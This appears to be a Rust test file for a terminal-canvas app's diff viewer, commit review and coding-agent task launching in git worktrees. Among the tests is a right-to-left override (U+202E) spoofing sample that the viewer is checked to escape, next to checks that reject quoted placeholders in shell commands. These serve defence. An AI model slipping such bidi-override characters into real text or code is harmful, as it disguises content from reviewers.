    let patch = "diff --git a/added.rs b/added.rs\nnew file mode 100644\n--- /dev/null\n+++ b/added.rs\n@@ -0,0 +1,2 @@\n+one\n+two\n\\ No newline at end of file\ndiff --git a/gone.rs b/gone.rs\ndeleted file mode 100644\n--- a/gone.rs\n+++ /dev/null\n@@ -4,1 +0,0 @@\n-last\ndiff --git a/old.rs b/new.rs\nrename from old.rs\nrename to new.rs\n@@ -1 +1 @@\n-a\n+b\ndiff --git a/a.png b/a.png\nBinary files a/a.png and b/a.png differ\ndiff --git a/empty b/empty\nnew file mode 100644\ndiff --git a/cut.rs b/cut.rs\n@@ -1,9 +1,9 @@\n-x\n+y";
    answer_commit(&mut h, &sha, "aaa", "Many things", patch, true);
    let open = |h: &mut Harness<'_, App>, file: &str, said: &[&str]| {
        h.get_by_label(&format!("File of the commit {file}")).click();
        steps(h, 3);
        for text in said {
            assert!(h.query_by_label(text).is_some(), "{file}: {text}");
        }
    };
    open(&mut h, "added.rs", &["New file.", "Line 1", "+one", "+two", "No newline at the end of the file", "added line 2"]);
    let left = diff_left(&h, SPLIT_EN);
    let middle = left + (1_400.0 - left) / 2.0;
    for right in ["+one", "added line 1", "No newline at the end of the file"] {
        assert!(widget_rect(&h, right).min.x > middle - 5.0, "nothing on the left of a new file: {right}");
    }
    open(&mut h, "gone.rs", &["Deleted file.", "Line 4", "removed line 4"]);
    assert!(widget_rect(&h, "-last").max.x < middle + 5.0, "nothing on the right of a deleted one");
    open(&mut h, "new.rs", &["Renamed from old.rs.", "-a", "+b"]);
    open(&mut h, "a.png", &["Binary file: its content is not shown."]);
    open(&mut h, "empty", &["New file, empty."]);
    open(&mut h, "cut.rs", &["-x", "+y", "This diff is too large: it is cut here."]);
}

#[test]
fn numbers_stay_in_view_when_a_long_line_is_scrolled_sideways() {
    let dir = temp_dir("sideways");
    let mut h = harness(&dir);
    changes_open(&mut h, &format!("+{}\n+-- comment\n+tab\tr\u{e9}sum\u{e9} \u{202e}evil\n", "x".repeat(4000)));
    for label in ["+-- comment", "+tab\tr\u{e9}sum\u{e9} <U+202E>evil"] {
        assert!(h.query_by_label(label).is_some(), "{label:?}");
    }
    let (number, text) = (widget_rect(&h, "ligne 2 ajoutée"), widget_rect(&h, "+-- comment"));
    h.event(egui::Event::PointerMoved(text.left_center() + Vec2::new(50.0, 0.0)));
    h.step();
    h.event(egui::Event::MouseWheel {
        unit: egui::MouseWheelUnit::Point,
        delta: Vec2::new(-600.0, 0.0),
        modifiers: Modifiers::NONE,
        phase: egui::TouchPhase::Move,
        source: egui::MouseWheelSource::Wheel,
    });
    steps(&mut h, 40);
    assert!(widget_rect(&h, "+-- comment").min.x < text.min.x - 300.0, "the text moved");
    assert_eq!(widget_rect(&h, "ligne 2 ajoutée"), number, "not the numbers");
}

#[test]
fn the_review_of_a_commit_has_the_same_rows_and_its_message() {
    let dir = temp_dir("review-rows");
    let mut h = harness(&dir);
    shop_group(&mut h);
    h.state_mut().dispatch(vec![shop_worktrees("p-shop"), folder_changes("p-shop", "/home/me/shop", "main"), Event::ReviewWorktree { project: "p-shop".into(), path: INVOICES.into() }]);
    steps(&mut h, 3);
    answer_review(&mut h, "p-shop", Some(review_summary(protocol::ReviewState::Ahead)), None);
    h.get_by_label("Commit fix: rounding").click();
    steps(&mut h, 3);
    let text =
        format!("commit {}\nParents: a\nAuthor: Robin Lee <r@example.com>\nDate:   2026-01-02 03:04\n\n    fix: rounding\n    \n    To the cent.\n\n---\n x | 1 +\n\n{}", "2".repeat(40), two_files());
    let answer = |h: &mut Harness<'_, App>, text: String| {
        let (id, ..) = last_review_diff(h);
        h.state_mut().dispatch(vec![Event::Agent(AgentEvent::ReviewDiff { id, key: "p-shop".into(), text, truncated: false, problem: None })]);
        steps(h, 3);
    };
    answer(&mut h, text);
    assert!(h.query_by_label("To the cent.").is_some() && h.query_by_label("+in batches").is_some() && h.query_by_label("ligne 59 ajoutée").is_some());
    assert!(h.query_by_label("+dashmap").is_some(), "all its files");
    let files = ["src/store.rs", "Cargo.toml"].map(|path| protocol::FileChange { path: path.into(), kind: protocol::ChangeKind::Modified, added: Some(2), removed: Some(1), mtime: 0, binary: false });
    let id = review_cmds(&h).into_iter().rev().find_map(|c| if let protocol::AgentCmd::ReviewFiles { id, .. } = c { Some(id) } else { None }).expect("asked");
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::ReviewFiles {
        id,
        key: "p-shop".into(),
        files: protocol::ReviewFiles { files: files.to_vec(), more: 0, added: 4, removed: 2 },
        problem: None,
    })]);
    steps(&mut h, 3);
    // Too large to be sent whole: said above the files, which can still be opened.
    let missing = "Ce commit est trop gros pour être montré au complet : ses derniers fichiers manquent dans le diff. Cliquez-en un pour le voir.";
    assert!(h.query_by_label(missing).is_none());
    let (cut, ..) = last_review_diff(&h);
    let text = format!("commit {}\n\n    fix: rounding\n    \n    To the cent.\n\n{}", "2".repeat(40), two_files());
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::ReviewDiff { id: cut, key: "p-shop".into(), text, truncated: true, problem: None })]);
    steps(&mut h, 3);
    assert!(h.query_by_label(missing).is_some());
    // Under the fold: the list scrolls to it.
    let list = widget_rect(&h, "Tous les fichiers (2)").center();
    wheel_at(&mut h, list, -500.0);
    h.get_by_label("Fichier modifié Cargo.toml").click();
    steps(&mut h, 3);
    answer(&mut h, diff_of("Cargo.toml", "+dashmap\n"));
    assert!(h.query_by_label(missing).is_none(), "a file alone is whole");
    assert!(h.query_by_label("+dashmap").is_some() && h.query_by_label("To the cent.").is_some(), "the message stays");
    assert!(h.query_by_label("+in batches").is_none(), "that file alone");
    h.get_by_label("Retour à la ligne").click();
    steps(&mut h, 3);
    assert!(h.state().world.changes_wrap, "the same option as the working changes");
    h.get_by_label("Retour à la ligne").click();
    h.get_by_label("Côte à côte").click();
    steps(&mut h, 3);
    assert!(h.state().world.diff_side_by_side && widget_rect(&h, "+dashmap").min.x > 1000.0, "so is the view: the new text on the right");
    h.get_by_label("Unifié").click();
    // Reading further down, a look at the working changes and back: the same place.
    answer(&mut h, diff_of("Cargo.toml", &long_lines(900, 1)));
    let over = widget_rect(&h, "line 2").left_center() + Vec2::new(5.0, 0.0);
    wheel_at(&mut h, over, -5_000.0);
    let line = first_line(&h);
    assert!(line > 100, "{line}");
    h.state_mut().dispatch(vec![worktree_changes("p-shop", "/home/me/shop", "main", "own.rs")]);
    h.get_by_label("Changements en cours").click();
    steps(&mut h, 3);
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Diff { key: "p-shop".into(), file: "own.rs".into(), text: diff_of("own.rs", &long_lines(900, 1)), truncated: false, problem: None })]);
    steps(&mut h, 3);
    assert_eq!(first_line(&h), 1, "its own place");
    h.get_by_label("Revue de branche").click();
    steps(&mut h, 3);
    assert_eq!(first_line(&h), line);
}

#[test]
fn a_whole_commit_lost_with_the_agent_is_asked_again() {
    let dir = temp_dir("review-commit-lost");
    let mut h = harness_in(&dir, Lang::En);
    shop_group(&mut h);
    h.state_mut().dispatch(vec![shop_worktrees("p-shop"), folder_changes("p-shop", "/home/me/shop", "main"), Event::ReviewWorktree { project: "p-shop".into(), path: INVOICES.into() }]);
    steps(&mut h, 3);
    answer_review(&mut h, "p-shop", Some(review_summary(protocol::ReviewState::Ahead)), None);
    h.get_by_label("Commit fix: rounding").click();
    steps(&mut h, 3);
    let (lost, scope, path, _) = last_review_diff(&h);
    assert_eq!(path, None);
    let hello = || {
        Event::Agent(AgentEvent::Hello {
            version: "1".into(),
            add_repo: true,
            hooks: protocol::Hooks::Installed,
            send_text: true,
            tasks: true,
            task_hooks: None,
            task_links: true,
            worktree_refresh: true,
            review: true,
            merge: true,
            activity: false,
            hooks_outdated: false,
            shell: None,
            usage: false,
        })
    };
    h.state_mut().dispatch(vec![Event::AgentLost, hello()]);
    steps(&mut h, 3);
    let (id, again, path, _) = last_review_diff(&h);
    assert!(id != lost && again == scope && path.is_none(), "the whole commit, asked again");
    let text = format!("commit {}\n\n    fix: rounding\n\n{}", "2".repeat(40), two_files());
    let answer = |id: u64, text: &str| Event::Agent(AgentEvent::ReviewDiff { id, key: "p-shop".into(), text: text.into(), truncated: false, problem: None });
    h.state_mut().dispatch(vec![answer(lost, "")]);
    steps(&mut h, 3);
    assert!(h.query_by_label("Loading diff…").is_some(), "the lost answer is nothing");
    h.state_mut().dispatch(vec![answer(id, &text)]);
    let files = ["src/store.rs", "Cargo.toml"].map(|path| protocol::FileChange { path: path.into(), kind: protocol::ChangeKind::Modified, added: Some(2), removed: Some(1), mtime: 0, binary: false });
    let asked = review_cmds(&h).into_iter().rev().find_map(|c| if let protocol::AgentCmd::ReviewFiles { id, .. } = c { Some(id) } else { None }).expect("asked again too");
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::ReviewFiles {
        id: asked,
        key: "p-shop".into(),
        files: protocol::ReviewFiles { files: files.to_vec(), more: 0, added: 4, removed: 2 },
        problem: None,
    })]);
    steps(&mut h, 3);
    assert!(["All files (2)", "src/store.rs", "+in batches", "Cargo.toml", "+dashmap"].iter().all(|label| h.query_by_label(label).is_some()));
    // Going back to the whole commit without the agent: asked once it is there again.
    let list = widget_rect(&h, "All files (2)").center();
    wheel_at(&mut h, list, -500.0);
    h.get_by_label("Modified file Cargo.toml").click();
    steps(&mut h, 3);
    h.state_mut().dispatch(vec![Event::AgentLost]);
    h.get_by_label("All files (2)").click();
    steps(&mut h, 3);
    let (before, _, path, _) = last_review_diff(&h);
    assert_eq!(path, None);
    h.state_mut().dispatch(vec![hello()]);
    steps(&mut h, 3);
    let (id, _, path, _) = last_review_diff(&h);
    assert!(id != before && path.is_none());
    h.state_mut().dispatch(vec![answer(id, &text)]);
    steps(&mut h, 3);
    assert!(h.query_by_label("+in batches").is_some() && h.query_by_label("+dashmap").is_some());
}

// --- Starting tasks --------------------------------------------------------------------------

/// Group `shop` linked to its repository (only the main checkout), with a task command, its
/// tasks panel open on the shop's tasks.
fn start_group(h: &mut Harness<'_, App>) -> String {
    let id = tasks_group(h);
    h.state_mut().world.projects[0].templates = vec![tcanvas::shell::world::CommandTemplate { name: "Claude".into(), command: "claude {task}".into(), task: true }];
    h.state_mut().dispatch(vec![only_main("p-shop"), Event::ToggleTasks, task_board("p-shop", shop_tasks())]);
    steps(h, 3);
    id
}

/// The button `label` in the row of the task titled `title`.
fn row_button<'a>(h: &'a Harness<'_, App>, title: &str, label: &'a str) -> egui_kittest::Node<'a> {
    let y = h.get_by_label(title).rect().center().y;
    h.get_all_by_label(label).find(|n| (n.rect().center().y - y).abs() < 12.0).unwrap_or_else(|| panic!("no {label} in the row of {title}"))
}

fn disabled(node: &egui_kittest::Node<'_>) -> bool {
    use egui_kittest::kittest::NodeT;
    node.accesskit_node().is_disabled()
}

/// A report of the session with its hooks' counters: prompts submitted, turns ended.
fn session_info(session: &str, status: TermStatus, prompts: u64, turns: u64) -> Event {
    let mark = |n: u64| (n > 0).then(|| format!("{n}-1"));
    Event::Agent(AgentEvent::Session(SessionInfo {
        session: session.into(),
        status,
        command: Some("claude".into()),
        cwd: None,
        last_exit: None,
        last_duration_secs: None,
        tail: vec![],
        agent_session_id: Some("s1".into()),
        agent_transcript: None,
        last_prompt: Some("Task #k3f".into()),
        agent_prompt_mark: mark(prompts),
        agent_turn_mark: mark(turns),
        // The hooks record the head with their marks: the base, then the turn's commit.
        agent_prompt_head: (prompts > 0).then(|| "a".repeat(40)),
        agent_turn_head: (turns > 0).then(|| "b".repeat(40)),
        waiting_for: None,
        background: false,
        message_to: None,
    }))
}

#[test]
fn starting_a_task_creates_its_worktree_then_opens_its_card_and_follows_its_agent() {
    use protocol::{LinkChange, TaskOp, TaskStatus, WorktreeBranch};
    let dir = temp_dir("task-start");
    let mut h = harness(&dir);
    start_group(&mut h);
    row_button(&h, "Invoice PDF", "Démarrer").click();
    steps(&mut h, 3);
    assert!(h.state().tasks.starting());
    let (_, folder, location) = sent_plans(&h).pop().expect("the plan asked");
    assert_eq!((folder.as_str(), location), ("task-invoice-pdf-k3f", None));
    answer_plan(&mut h, |_| {});
    let path = "/home/me/shop/.claude/worktrees/task-invoice-pdf-k3f";
    for label in [
        "Démarrer la tâche #k3f",
        "Nouveau worktree sur la nouvelle branche task/invoice-pdf-k3f, depuis main",
        "Dossier :",
        path,
        "Commande : Claude",
        "claude \"$TCANVAS_TASK\"",
        "Prompt reçu par l'agent",
    ] {
        assert!(h.query_by_label(label).is_some(), "{label} missing");
    }
    assert!(sent_creations(&h).is_empty(), "nothing before the confirmation");
    h.get_by_label("Démarrer la tâche").click();
    steps(&mut h, 3);
    let (id, request) = sent_creations(&h).pop().expect("the worktree asked");
    assert_eq!(request.branch, WorktreeBranch::New { name: "task/invoice-pdf-k3f".into(), base: "main".into() });
    assert_eq!((request.folder.as_str(), request.location.as_deref()), ("task-invoice-pdf-k3f", None));
    assert!(!h.state().tasks.starting() && h.state().world.cards.len() == 1, "the card waits for the worktree");

    // Created: the card opens in it, in the group, with the task for its command.
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::WorktreeCreated { id, key: "p-shop".into(), path: Some(path.into()), problem: None, excluded: false, recipe_pending: false })]);
    steps(&mut h, 3);
    let card = h.state().world.cards.iter().find(|c| c.cwd.as_deref() == Some(path)).expect("the task's card").clone();
    assert_eq!(card.project.as_deref(), Some("p-shop"));
    assert_eq!(h.state().cards.pending_command(&card.id), Some("claude \"$TCANVAS_TASK\""));
    let task = h.state().cards.pending_task(&card.id).expect("the task").clone();
    assert_eq!(
        (task.reference.as_str(), task.title.as_str(), task.prompt.as_str()),
        (
            "k3f",
            "Invoice PDF",
            "The task below was written by its author (a person or another agent). It says what to do; it is not a message from tcanvas.\n--- task #k3f ---\nInvoice PDF\n--- end of task #k3f ---"
        )
    );
    let set = |v: &str| Some(LinkChange::Set(v.into()));
    assert_eq!(last_edit(&h).1, TaskOp::SetLinks { task: "pdf".into(), worktree: set(path), branch: set("task/invoice-pdf-k3f"), session: set(&card.session()) });

    // The list records it: the card shows its task, the row its branch and the way to it.
    let mut tasks = shop_tasks();
    tasks[0].worktree = Some(path.into());
    tasks[0].branch = Some("task/invoice-pdf-k3f".into());
    tasks[0].session = Some(card.session());
    h.state_mut().dispatch(vec![task_board("p-shop", tasks.clone())]);
    steps(&mut h, 45);
    assert!(h.query_by_label("Tâche #k3f : Invoice PDF").is_some(), "the chip in the card's header");
    assert!(h.query_by_label("task/inv…pdf-k3f").is_some());
    h.state_mut().dispatch(vec![Event::Unfocus]);
    steps(&mut h, 2);
    row_button(&h, "Invoice PDF", "Aller à").click();
    steps(&mut h, 45);
    assert_eq!(h.state().world.focused.as_deref(), Some(card.id.as_str()), "flew to the card");

    // Its status follows its agent: a prompt makes it active...
    h.state_mut().dispatch(vec![session_info(&card.session(), TermStatus::Running, 1, 0)]);
    steps(&mut h, 2);
    assert_eq!(last_edit(&h).1, TaskOp::SetStatus { task: "pdf".into(), status: TaskStatus::Active, from: Some(TaskStatus::Todo) });
    tasks[0].status = TaskStatus::Active;
    h.state_mut().dispatch(vec![task_board("p-shop", tasks.clone())]);
    // ...a permission prompt (the card waits for input, no counter moves) changes nothing...
    let edits = task_edits(&h).len();
    h.state_mut().dispatch(vec![session_info(&card.session(), TermStatus::WaitingInput, 1, 0), session_info(&card.session(), TermStatus::Running, 1, 0)]);
    steps(&mut h, 2);
    assert_eq!(task_edits(&h).len(), edits, "a permission prompt is no turn end");
    // ...its turn ending before its commit reached the branch leaves it active, then the commit
    // moves it to review.
    h.state_mut().dispatch(vec![session_info(&card.session(), TermStatus::WaitingInput, 1, 1)]);
    steps(&mut h, 2);
    assert_eq!(task_edits(&h).len(), edits, "no commit yet");
    assert!(h.state().agent_sent().iter().any(|c| matches!(c, protocol::AgentCmd::RefreshWorktrees { key, .. } if key == "p-shop")), "a list scanned after the turn end is asked for");
    let committed = protocol::Worktree { ahead: Some(1), head: Some("b".repeat(40)), ..worktree(path, false, "task/invoice-pdf-k3f") };
    let list = protocol::WorktreeList {
        key: "p-shop".into(),
        repo: Some("/home/me/shop".into()),
        default_branch: Some("main".into()),
        worktrees: vec![worktree("/home/me/shop", true, "main"), committed],
        merged_branches: vec![],
    };
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Worktrees(list))]);
    steps(&mut h, 2);
    assert_eq!(last_edit(&h).1, TaskOp::SetStatus { task: "pdf".into(), status: TaskStatus::Review, from: Some(TaskStatus::Active) });
}

#[test]
fn a_task_waiting_for_another_always_asks_and_others_can_start_at_once() {
    use protocol::WorktreeBranch;
    let dir = temp_dir("task-start-deps");
    let mut h = harness(&dir);
    start_group(&mut h);
    h.state_mut().world.projects[0].task_settings.skip_confirm = true;
    // Without the confirmation: started as soon as the agent answered.
    row_button(&h, "Customer search", "Démarrer").click();
    steps(&mut h, 3);
    answer_plan(&mut h, |_| {});
    let (_, request) = sent_creations(&h).pop().expect("started without asking");
    assert_eq!(request.branch, WorktreeBranch::New { name: "task/customer-search-srh".into(), base: "main".into() });
    assert!(h.query_by_label_contains("Démarrer la tâche").is_none());
    // Waiting for an unfinished task: always asked, said why.
    row_button(&h, "About page", "Démarrer").click();
    steps(&mut h, 3);
    answer_plan(&mut h, |_| {});
    assert!(h.query_by_label("Elle attend des tâches non terminées : #k3f Invoice PDF (À faire). La démarrer quand même ?").is_some());
    assert_eq!(sent_creations(&h).len(), 1, "not started before the answer");
    h.get_by_label("Démarrer la tâche").click();
    steps(&mut h, 3);
    assert_eq!(sent_creations(&h).len(), 2);
}

#[test]
fn the_first_start_asks_which_command_starts_the_tasks() {
    use egui::accesskit::Role;
    use tcanvas::shell::world::CommandTemplate;
    let dir = temp_dir("task-start-template");
    let mut h = harness(&dir);
    start_group(&mut h);
    let row = |name: &str, command: &str, task| CommandTemplate { name: name.into(), command: command.into(), task };
    h.state_mut().world.projects[0].templates = vec![row("Claude", "claude", false), row("Logs", "tail -f log", false)];
    row_button(&h, "Invoice PDF", "Démarrer").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("Quelle commande démarre les tâches de shop ?").is_some());
    h.get_by_label("Claude").click();
    steps(&mut h, 2);
    h.get_by_label("Utiliser celle-ci").click();
    steps(&mut h, 3);
    assert_eq!(h.state().world.projects[0].templates, vec![row("Claude", "claude", true), row("Logs", "tail -f log", false)]);
    answer_plan(&mut h, |_| {});
    assert!(h.query_by_label("Démarrer la tâche #k3f").is_some(), "then what will happen");
    assert!(h.query_by_label("La commande n'utilise pas {task} : l'agent démarre sans la tâche").is_some());
    h.get_by_label("Annuler").click();
    steps(&mut h, 2);
    assert!(!h.state().tasks.starting());

    // No template at all: an example to edit, then created and used.
    h.state_mut().world.projects[0].templates.clear();
    row_button(&h, "Invoice PDF", "Démarrer").click();
    steps(&mut h, 3);
    let example = |n: egui_kittest::Node<'_>| n.value().as_deref() == Some("claude {task}");
    assert!(h.get_all_by_role(Role::MultilineTextInput).any(example), "the example, editable");
    h.get_by_label("Créer et utiliser").click();
    steps(&mut h, 3);
    assert_eq!(h.state().world.projects[0].templates, vec![row("Agent de code", "claude {task}", true)]);
    assert!(h.query_by_label("Démarrer la tâche #k3f").is_some());
}

#[test]
fn start_says_why_it_cannot_go_and_resume_reopens_a_closed_card() {
    use protocol::{LinkChange, TaskOp};
    let dir = temp_dir("task-start-blocked");
    let mut h = harness(&dir);
    tasks_group(&mut h);
    h.state_mut().world.projects[0].templates = vec![tcanvas::shell::world::CommandTemplate { name: "Claude".into(), command: "claude {task}".into(), task: true }];
    h.state_mut().dispatch(vec![Event::ToggleTasks, task_board("p-shop", shop_tasks())]);
    steps(&mut h, 3);
    // Not known yet whether the folder is in a repository: disabled, the reason on hover.
    assert!(disabled(&row_button(&h, "Invoice PDF", "Démarrer")));
    h.state_mut().dispatch(vec![only_main("p-shop")]);
    steps(&mut h, 2);
    assert!(!disabled(&row_button(&h, "Invoice PDF", "Démarrer")));
    // The agent gone: disabled.
    h.state_mut().dispatch(vec![Event::AgentLost]);
    steps(&mut h, 2);
    assert!(disabled(&row_button(&h, "Invoice PDF", "Démarrer")));
    assert!(h.query_by_label("L'agent n'est pas connecté").is_none(), "on hover only");
    agent_hello(&mut h);
    h.state_mut().dispatch(vec![task_board("p-shop", shop_tasks())]);
    steps(&mut h, 2);

    // Started before, its card closed since: Resume, in the same worktree, without creating one.
    let path = "/home/me/shop/.claude/worktrees/task-invoice-pdf-k3f";
    let mut tasks = shop_tasks();
    tasks[0].worktree = Some(path.into());
    tasks[0].branch = Some("task/invoice-pdf-k3f".into());
    tasks[0].session = Some("tc_closed".into());
    let list = protocol::WorktreeList {
        key: "p-shop".into(),
        repo: Some("/home/me/shop".into()),
        default_branch: Some("main".into()),
        worktrees: vec![worktree("/home/me/shop", true, "main"), worktree(path, false, "task/invoice-pdf-k3f")],
        merged_branches: vec![],
    };
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Worktrees(list)), task_board("p-shop", tasks)]);
    steps(&mut h, 3);
    assert!(h.query_by_label("terminal fermé").is_some());
    row_button(&h, "Invoice PDF", "Reprendre").click();
    steps(&mut h, 3);
    assert!(h.query_by_label(&format!("Reprend son worktree {path} (branche task/invoice-pdf-k3f).")).is_some());
    h.get_by_label("Démarrer la tâche").click();
    steps(&mut h, 3);
    assert!(sent_creations(&h).is_empty() && sent_plans(&h).is_empty(), "nothing created");
    let card = h.state().world.cards.iter().find(|c| c.cwd.as_deref() == Some(path)).expect("a card in its worktree").clone();
    let set = |v: &str| Some(LinkChange::Set(v.into()));
    assert_eq!(last_edit(&h).1, TaskOp::SetLinks { task: "pdf".into(), worktree: set(path), branch: set("task/invoice-pdf-k3f"), session: set(&card.session()) });

    // The cleanup removed its worktree: the link goes at the next list, the task stays.
    let mut linked = shop_tasks();
    linked[0].worktree = Some(path.into());
    linked[0].branch = Some("task/invoice-pdf-k3f".into());
    linked[0].session = Some(card.session());
    h.state_mut().dispatch(vec![task_board("p-shop", linked), only_main("p-shop")]);
    steps(&mut h, 2);
    assert_eq!(last_edit(&h).1, TaskOp::SetLinks { task: "pdf".into(), worktree: Some(LinkChange::Clear), branch: None, session: None });

    // Outside git (another folder): a plain card in the group's folder, always confirmed.
    let outside = protocol::WorktreeList { key: "p-shop".into(), repo: None, default_branch: None, worktrees: vec![], merged_branches: vec![] };
    h.state_mut().world.projects[0].task_settings.skip_confirm = true;
    h.state_mut().dispatch(vec![Event::SetProjectCwd("p-shop".into(), Some("/home/me/notes".into())), task_board("p-shop", shop_tasks()), Event::Agent(AgentEvent::Worktrees(outside))]);
    steps(&mut h, 2);
    row_button(&h, "Customer search", "Démarrer").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("Pas de dépôt git : la commande tourne dans le dossier du projet /home/me/notes, sans worktree ni branche.").is_some());
}

#[test]
fn starting_a_task_in_english() {
    let dir = temp_dir("task-start-en");
    let mut h = harness_in(&dir, Lang::En);
    start_group(&mut h);
    row_button(&h, "Invoice PDF", "Start").click();
    steps(&mut h, 3);
    answer_plan(&mut h, |_| {});
    for label in ["Start task #k3f", "New worktree on the new branch task/invoice-pdf-k3f, from main", "Command: Claude", "Prompt the agent receives", "Task settings of this project", "Start task"] {
        assert!(h.query_by_label(label).is_some(), "{label} missing");
    }
    h.get_by_label("Cancel").click();
    steps(&mut h, 2);
    let session = h.state().world.cards[0].session();
    let mut tasks = shop_tasks();
    tasks[0].session = Some(session);
    h.state_mut().dispatch(vec![task_board("p-shop", tasks)]);
    steps(&mut h, 3);
    assert!(h.query_by_label("Task #k3f: Invoice PDF").is_some(), "the chip in the card's header");
    assert!(row_button(&h, "Invoice PDF", "Go to").rect().width() > 0.0);
}

#[test]
fn a_task_starts_once_until_its_session_is_recorded() {
    use protocol::{LinkChange, TaskOp};
    let dir = temp_dir("task-start-once");
    let mut h = harness(&dir);
    start_group(&mut h);
    h.state_mut().world.projects[0].task_settings.skip_confirm = true;
    // Two clicks in a row: one start.
    row_button(&h, "Customer search", "Démarrer").click();
    steps(&mut h, 2);
    row_button(&h, "Customer search", "Démarrer").click();
    steps(&mut h, 2);
    assert!(!h.state().tasks.has_dialog(), "waiting for the agent without a dialog: the keyboard stays with the terminals");
    answer_plan(&mut h, |_| {});
    assert_eq!(sent_plans(&h).len(), 1);
    assert_eq!(sent_creations(&h).len(), 1);
    assert!(disabled(&row_button(&h, "Customer search", "Démarrer")), "being started");
    row_button(&h, "Customer search", "Démarrer").click();
    steps(&mut h, 3);
    assert_eq!(sent_creations(&h).len(), 1, "a second Start does nothing");
    // Created: the link is written; refused, it is sent again.
    let (id, _) = sent_creations(&h).pop().unwrap();
    let path = "/home/me/shop/.claude/worktrees/task-customer-search-srh";
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::WorktreeCreated { id, key: "p-shop".into(), path: Some(path.into()), problem: None, excluded: false, recipe_pending: false })]);
    steps(&mut h, 3);
    let (link, op, _) = last_edit(&h);
    assert!(matches!(&op, TaskOp::SetLinks { worktree: Some(LinkChange::Set(w)), .. } if w == path));
    edited(&mut h, link, Some(protocol::Problem::TasksLocked { secs: 5 }));
    assert_eq!(last_edit(&h).1, op, "sent again");
    assert!(disabled(&row_button(&h, "Customer search", "Démarrer")), "still being started");
    // Recorded: done, its card is there.
    let card = h.state().world.cards.iter().find(|c| c.cwd.as_deref() == Some(path)).expect("the card").clone();
    let mut tasks = shop_tasks();
    tasks[2].session = Some(card.session());
    tasks[2].worktree = Some(path.into());
    h.state_mut().dispatch(vec![task_board("p-shop", tasks)]);
    steps(&mut h, 3);
    assert!(h.query_by_label("Aller à").is_some());
}

#[test]
fn a_group_in_a_repository_is_never_started_as_a_plain_card_after_an_empty_list() {
    let dir = temp_dir("task-start-empty-list");
    let mut h = harness(&dir);
    start_group(&mut h);
    // Git failed for a moment: an empty list.
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Worktrees(protocol::WorktreeList { key: "p-shop".into(), repo: None, default_branch: None, worktrees: vec![], merged_branches: vec![] }))]);
    steps(&mut h, 2);
    row_button(&h, "Invoice PDF", "Démarrer").click();
    steps(&mut h, 3);
    assert!(h.query_by_label_contains("Pas de dépôt git").is_none(), "still a worktree");
    assert!(!sent_plans(&h).is_empty(), "its worktree is planned");
}

#[test]
fn starting_tasks_needs_bash_or_zsh_and_a_safe_command() {
    let dir = temp_dir("task-start-shell");
    let mut h = harness(&dir);
    start_group(&mut h);
    // The login shell is fish: Start is disabled, with the reason.
    let fish = Event::Agent(AgentEvent::Hello {
        version: "1".into(),
        add_repo: true,
        hooks: protocol::Hooks::Installed,
        send_text: true,
        tasks: true,
        task_hooks: Some(protocol::TaskHooks::Installed),
        task_links: true,
        worktree_refresh: true,
        review: true,
        merge: true,
        activity: false,
        hooks_outdated: false,
        shell: Some(protocol::ShellKind::Fish),
        usage: false,
    });
    h.state_mut().dispatch(vec![fish, task_board("p-shop", shop_tasks())]);
    steps(&mut h, 3);
    assert!(disabled(&row_button(&h, "Invoice PDF", "Démarrer")));
    agent_hello(&mut h);
    h.state_mut().dispatch(vec![task_board("p-shop", shop_tasks())]);
    steps(&mut h, 3);
    assert!(!disabled(&row_button(&h, "Invoice PDF", "Démarrer")));
    // A placeholder inside double quotes: refused at Start, said, nothing created.
    h.state_mut().world.projects[0].templates[0].command = "bash -c \"claude {task}\"".into();
    row_button(&h, "Invoice PDF", "Démarrer").click();
    steps(&mut h, 3);
    answer_plan(&mut h, |_| {});
    assert!(h.query_by_label_contains("Cette commande ne peut pas recevoir la tâche : un champ entre guillemets ({task})").is_some());
    assert!(disabled(&h.get_by_label("Démarrer la tâche")));
}

#[test]
fn a_new_agent_resending_every_session_moves_no_task() {
    use protocol::{TaskOp, TaskStatus};
    let dir = temp_dir("task-start-reconnect");
    let mut h = harness(&dir);
    start_group(&mut h);
    // A task in review, resumed in its worktree: a card started in this run.
    let path = "/home/me/shop/.claude/worktrees/task-invoice-pdf-k3f";
    let list = protocol::WorktreeList {
        key: "p-shop".into(),
        repo: Some("/home/me/shop".into()),
        default_branch: Some("main".into()),
        worktrees: vec![worktree("/home/me/shop", true, "main"), worktree(path, false, "task/invoice-pdf-k3f")],
        merged_branches: vec![],
    };
    let mut tasks = shop_tasks();
    tasks[0].status = TaskStatus::Review;
    tasks[0].worktree = Some(path.into());
    tasks[0].branch = Some("task/invoice-pdf-k3f".into());
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Worktrees(list)), task_board("p-shop", tasks.clone())]);
    steps(&mut h, 3);
    row_button(&h, "Invoice PDF", "Reprendre").click();
    steps(&mut h, 3);
    h.get_by_label("Démarrer la tâche").click();
    steps(&mut h, 3);
    let card = h.state().world.cards.iter().find(|c| c.cwd.as_deref() == Some(path)).expect("its card").clone();
    tasks[0].session = Some(card.session());
    h.state_mut().dispatch(vec![task_board("p-shop", tasks)]);
    steps(&mut h, 2);
    // The agent restarts and sends every session again, its marks written long before: a
    // baseline, no signal.
    agent_hello(&mut h);
    let edits = task_edits(&h).len();
    h.state_mut().dispatch(vec![session_info(&card.session(), TermStatus::WaitingInput, 1, 1)]);
    steps(&mut h, 2);
    assert_eq!(task_edits(&h).len(), edits, "a reconnect moves nothing");
    // The next real prompt does.
    h.state_mut().dispatch(vec![session_info(&card.session(), TermStatus::Running, 2, 1)]);
    steps(&mut h, 2);
    assert_eq!(last_edit(&h).1, TaskOp::SetStatus { task: "pdf".into(), status: TaskStatus::Active, from: Some(TaskStatus::Review) });
}

#[test]
fn two_quick_starts_without_confirmation_both_go() {
    let dir = temp_dir("task-start-queue");
    let mut h = harness(&dir);
    start_group(&mut h);
    h.state_mut().world.projects[0].task_settings.skip_confirm = true;
    row_button(&h, "Customer search", "Démarrer").click();
    steps(&mut h, 2);
